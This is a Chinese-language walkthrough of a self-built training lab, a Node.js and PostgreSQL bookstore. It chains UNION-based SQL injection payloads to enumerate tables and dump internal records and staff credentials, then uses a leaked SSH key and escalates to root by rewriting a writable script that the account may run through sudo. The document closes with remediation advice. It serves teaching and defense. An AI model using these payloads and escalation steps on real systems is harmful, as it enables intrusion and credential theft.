# Northgate Books — Writeup（全链）

自主训练靶机（Node.js + PostgreSQL），考察 UNION SELECT 注入在
PostgreSQL 严格类型系统下的打法。以下从全新靶机初始状态出发，
Flag 值不在本文写出，以实际取得 / 仓库 Manifest 为准。

## 1. 侦察：找到注入点

浏览书店目录与搜索页，观察网络请求：图书搜索走
`GET /api/search?q=<关键词>`，返回 JSON 结果集，每行含
`id, title, author, price, stock, published_year` 六个字段。

在关键词里放一个单引号 `'`，接口返回 500 且错误信息带有
PostgreSQL 风格的措辞（如 `syntax error at or near ...`），
说明关键词被直接拼接进 SQL 字符串，且后端数据库是 PostgreSQL。

原查询大致是：

```sql
SELECT id, title, author, price, stock, published_year FROM books
WHERE title ILIKE '%<q>%' OR author ILIKE '%<q>%' ORDER BY id
```

注入时用 `' UNION SELECT ...--` 闭合前面的字符串并注释掉尾部
（注意 `--` 后在部分客户端需带空格或直接用 `--` 结尾亦可，
因为尾部已被注释）。

## 2. 探列数

UNION 要求两侧列数相同。用 NULL 递增探测：

```
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
...
' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--
```

前几次报列数不匹配的错误，6 个 NULL 时返回 200，结果集为
**6 列**，与正常搜索 JSON 的六个字段一致。

## 3. PostgreSQL 类型严格性（与 MySQL 的关键差异）

在 MySQL 里把字符串塞进整数列往往被隐式转换、不报错；
PostgreSQL 不行。试着把文本放进第一列：

```
' UNION SELECT 'x',NULL,NULL,NULL,NULL,NULL--
```

返回 500，错误类似 `UNION types integer and text cannot be matched`
或 `invalid input syntax for type integer`。原因是结果集列类型为
`id(int), title(text), author(text), price(numeric), stock(int),
published_year(int)`，UNION 两侧对应列类型必须兼容，整数与文本
属于不同类型类别、无隐式转换。

打法：数值列用 NULL 占位（NULL 与任意类型兼容），要带出的数据
只放进文本列 `title`、`author`；确实需要把数值转文本时用
`CAST(x AS text)` 或 `x::text`。

先验证文本列可用：

```
' UNION SELECT NULL,'hello','world',NULL,NULL,NULL--
```

返回 200 且 JSON 中出现 `title=hello, author=world`。

## 4. information_schema 枚举

把表名带到 title 列：

```
' UNION SELECT NULL,table_name,NULL,NULL,NULL,NULL
FROM information_schema.tables WHERE table_schema='public'--
```

可以看到除 `books`、`categories`、`users` 等业务表外，还有
`internal_records`（内部记录）、`staff_migration_accounts`
（旧系统迁移账号）、`admin_notes`（店内备忘）等非公开表。

再枚举列名（以 internal_records 为例）：

```
' UNION SELECT NULL,column_name,data_type,NULL,NULL,NULL
FROM information_schema.columns WHERE table_name='internal_records'--
```

得到 `id, kind, title, body, updated_at`。同理可枚举
`staff_migration_accounts` 的 `username, temp_password, note`。

## 5. UNION 读 Web Flag（内部采购令牌）

把内部记录的标题与正文放进两个文本列：

```
' UNION SELECT NULL,title,body,NULL,NULL,NULL FROM internal_records--
```

返回的记录中包含采购令牌，即第一枚 Flag（格式
`TTP{16 位小写 base32}`，实际值以响应为准），提交
「内部采购令牌」一题。

## 6. 读迁移凭据，登录店员后台读 Admin Flag

枚举时注意到的 `staff_migration_accounts` 保存着旧系统迁移的
店员临时口令。同样用 UNION 带出：

```
' UNION SELECT NULL,username,temp_password,NULL,NULL,NULL
FROM staff_migration_accounts--
```

拿到店员用户名与以 `tmp-` 开头的临时口令后，用正常登录接口
（页面登录或 `POST /api/login`）以店员身份登录，再访问店员
后台 `/admin`（或 `GET /api/admin/overview`），店内备忘
`admin_notes` 中有供应商结算复核码，即 User Flag。

注意：普通会员账号访问后台接口会被 403 拒绝，必须用注入读到的
店员凭据建立真实店员会话。

## 系统阶段：SSH 登录与 sudo 提权（Root Flag）

店员备忘中还有一条「运维 SSH 私钥（ops）」：门店服务器运维账号
`bookstore`，SSH 端口 2222，仅公钥认证。把备忘中的私钥保存为
文件并收紧权限后即可登录：

```sh
chmod 600 ops_id_ed25519
ssh -i ops_id_ed25519 -p 2222 bookstore@<target>
```

登录后先看当前账号的 sudo 权限：

```sh
sudo -l
# (root) NOPASSWD: /opt/bookstore/scripts/backup.sh
```

误配置在于：被允许以 root 免密执行的备份脚本
`/opt/bookstore/scripts/backup.sh` 属主是 `bookstore` 且可写，
执行内容由低权限账号决定。改写脚本再经 sudo 执行即可提权：

```sh
printf '#!/bin/sh\ncat /root/root.txt\n' > /opt/bookstore/scripts/backup.sh
chmod +x /opt/bookstore/scripts/backup.sh
sudo /opt/bookstore/scripts/backup.sh
```

输出即 Root Flag。

## 修复建议

- **参数化查询**：搜索关键词用占位符绑定（node-postgres 的
  `$1` 参数），不要字符串拼接 SQL；ILIKE 模式串在参数内构造，
  并转义 `%`、`_`、`\` 等通配符。
- **最小权限数据库账号**：应用账号只授予业务表所需权限，
  内部记录、迁移账号、备忘表不应与公开搜索共用可读权限；
  迁移临时口令应过期失效并强制改密，明文存储更不可取。
- **错误信息收敛**：生产环境不要把数据库原始错误返回给客户端，
  统一返回通用错误并在服务端记录日志，避免给枚举提供反馈。
- **纵深防御**：对搜索输入做长度与字符集校验只是辅助，
  不能替代参数化；同时审计其他拼接 SQL 的遗留接口。
- **私钥与 sudo 治理**：运维私钥不得存放在业务备忘中，应使用
  密钥管理服务并定期轮换；sudo 授权的脚本必须 root 属主且低权限
  账号不可写，授权范围最小化并审计。

## 公开参考

- PortSwigger Web Security Academy, *SQL injection UNION attacks*：
  https://portswigger.net/web-security/sql-injection/union-attacks
- logicbreaker, *SQL injection UNION attack, retrieving multiple
  values in a single column*：
  https://logicbreaker.sh/writeup/sql-injection-union-attack-retrieving-multiple-values-in-a-single-column
- bahadir-sahin, *SQL injection UNION attack: determining the
  number of columns*：
  https://bahadir-sahin.dev/blog/sql-injection-union-determining-number-of-columns/
- PostgreSQL 类型解析（UNION/CASE 类型匹配）：
  https://www.typeerror.org/docs/postgresql~9.5/typeconv-union-case
